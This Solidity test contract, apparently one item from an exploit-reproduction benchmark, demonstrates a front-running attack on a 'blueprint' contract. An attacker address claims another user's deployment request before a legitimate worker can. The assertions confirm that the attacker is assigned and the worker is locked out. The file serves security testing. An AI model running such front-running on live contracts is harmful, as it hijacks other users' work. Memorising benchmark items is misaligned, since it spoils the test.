// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xBEEF);
        address worker1 = address(0x1111);
        address worker2 = address(0x2222);
        address attacker = address(0xA77AC4);

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));

        bytes32 reqA = _createRequest(user, pidA);
        bytes32 reqB = _createRequest(user, pidB);

        _registerWorker(worker1);
        bool okBefore = _claimProbe("worker_claim", worker1, pidA, reqA);
        assertTrue(okBefore, "legit worker could not claim before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        _registerWorker(worker2);
        bool okAfter = _claimProbe("worker_claim", worker2, pidB, reqB);
        assertFalse(okAfter, "legit worker claimed after attacker");

        (, address assigned) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assigned, attacker, "attacker not assigned");
    }

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function _registerWorker(address w) internal {
        vm.prank(w);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _claimProbe(string memory label, address caller, bytes32 pid, bytes32 req)
        internal
        returns (bool)
    {
        vm.prank(caller);
        return _probe(
            label,
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }
}
